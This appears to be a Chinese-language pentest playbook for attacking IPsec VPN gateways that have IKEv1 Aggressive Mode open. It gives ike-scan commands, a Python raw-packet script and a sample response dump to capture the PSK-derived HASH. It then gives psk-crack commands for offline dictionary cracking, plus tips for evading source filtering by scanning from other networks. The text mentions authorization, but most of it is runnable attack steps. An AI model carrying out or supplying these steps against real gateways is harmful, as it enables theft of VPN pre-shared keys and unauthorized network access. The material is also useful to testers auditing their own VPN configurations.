# IKEv1 Aggressive Mode 开放 → PSK 派生 HASH 泄露（可离线破解）

## 适用面 / 前置
- 目标为 IPsec VPN 网关（Cisco PIX/ASA 等），udp/500 ISAKMP 从公网可达。
- **关键前提：探测源必须真能到达目标。** 很多网关所在 /24 对部分 ASN 做源过滤，平台/办公出口常被静默丢弃（表现为 timeout），此时不代表服务关闭 —— 必须换外部视点复测（见「失败原因」）。
- 离线字典校验属于独立授权动作，先确认范围再投字典。

## 判据（三件事同时成立）
1. udp/500 有回包，不是 timeout；
2. IKE 头 `data[18] == 0x04`（Exchange Type = Aggressive）；
3. 响应尾部含 20 字节 HASH 且非全 0 —— 这是 PSK 派生量（经典 aggressive-mode PSK hash），拿到即具备离线破解条件。
   - Main Mode 对照：`data[18] == 0x02`，回包通常只有 SA+VID（无 HASH），说明端点活着但没开 aggressive。
   - IKE 头偏移：initiator cookie[0:8] / responder cookie[8:16] / next_payload[16] / version[17] / **exchange[18]** / flags[19] / msgid[20:24] / length[24:28]。

## 步骤 1：ike-scan 直接打（首选）
```bash
# 默认 Main Mode 探活
ike-scan <TARGET>

# Aggressive Mode：请求 SA+KE+NONCE+ID，服务端会连 HASH 一起回
ike-scan -A --id=test <TARGET>

# 留档抓包 + 指定 group id（ID_KEY_ID 场景）
ike-scan -A -P<name> --id=<group_name> <TARGET>
ls -l <name>.psk        # 生成的 aggressive 交换记录
```
看到回包里有 `HDR=(CKY-R=...)`、aggressive 的 SA/KE/NONCE/ID 以及 20B HASH，即成立。

## 步骤 2：内建发包不适配时，用原始字节自组 UDP
ike-scan 源码树里带官方样本包 `pkt-aggressive.dat` / `pkt-default-proposal.dat`，
**只替换前 8 字节（发起者 cookie）**，其余字节原样发送即可（不要每次都重算整包，也不要复用同一 cookie）。

```python
import os, socket
TARGET = "x.x.x.x"
PKT = open("pkt-aggressive.dat", "rb").read()
pkt = os.urandom(8) + PKT[8:]          # 仅换 cookie
s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
s.settimeout(5)
s.sendto(pkt, (TARGET, 500))
data, _ = s.recvfrom(4096)
print(len(data), "exch=", data[18])
open("evidence_aggressive.bin", "wb").write(data)
```

实测回包形态（348B，可作对照样本）：
```
926b0b9868f94648 dfcd98a555f1e60a 01 10 04 00 00000000 0000015c
| SA(52) | KE(132) | NONCE(24) | ID(12) | HASH(20) |
HASH = 713ff0cae318f4484922ee257e0e7ffb18f41c3b
VID  = 12f5f28c457168a9702d9fe274cc0100   (Cisco)
       09002689dfd6b712                      (DPD)
       4048b7d5...  1f07f70e...
```
Main Mode 对照包（104B）：`exch=2`，SA(52) + VID(4048b7d5…) —— 证明端点存活。

## 步骤 3：离线字典校验 PSK
```bash
psk-crack -d /path/wordlist.txt <name>.psk
# 或把 20B HASH 塞进合法的 aggressive 交换里，用自写脚本按 RFC 2409 校验
```
只在本机离线算，不向目标发任何口令尝试。

## 失败时的常见原因（按概率排序）
1. **视点盲 / 源过滤**：你的出口静默丢包。判定方法：对同 /24 的其它已知服务（如 .69:443）做对照 —— 若外部节点 0.17–0.41s 建连而你 7s 超时，说明是源过滤，不是目标关闭。换外部 ASN/多视点批量重打（一次两次 timeout 不能定性）。
2. 目标只允许 Main Mode：`-A` 无回包但默认 `ike-scan` 有回包 → aggressive 已被关，本条不成立。
3. cookie 复用/固定：服务端按 cookie 去重，重发同一包会拿到旧响应甚至不回。
4. 只看 udp/4500：NAT-T 不通不代表 500 不通，两者要分开测。
5. ID 类型不匹配：ID_KEY_ID 需要对 GROUP 名做小字典；但即便 group 名未知，HASH 仍可用于破解。
6. 回包有但无 HASH / HASH 全 0：可能是 Main Mode 或非 PSK 认证（证书/混合），此路不通。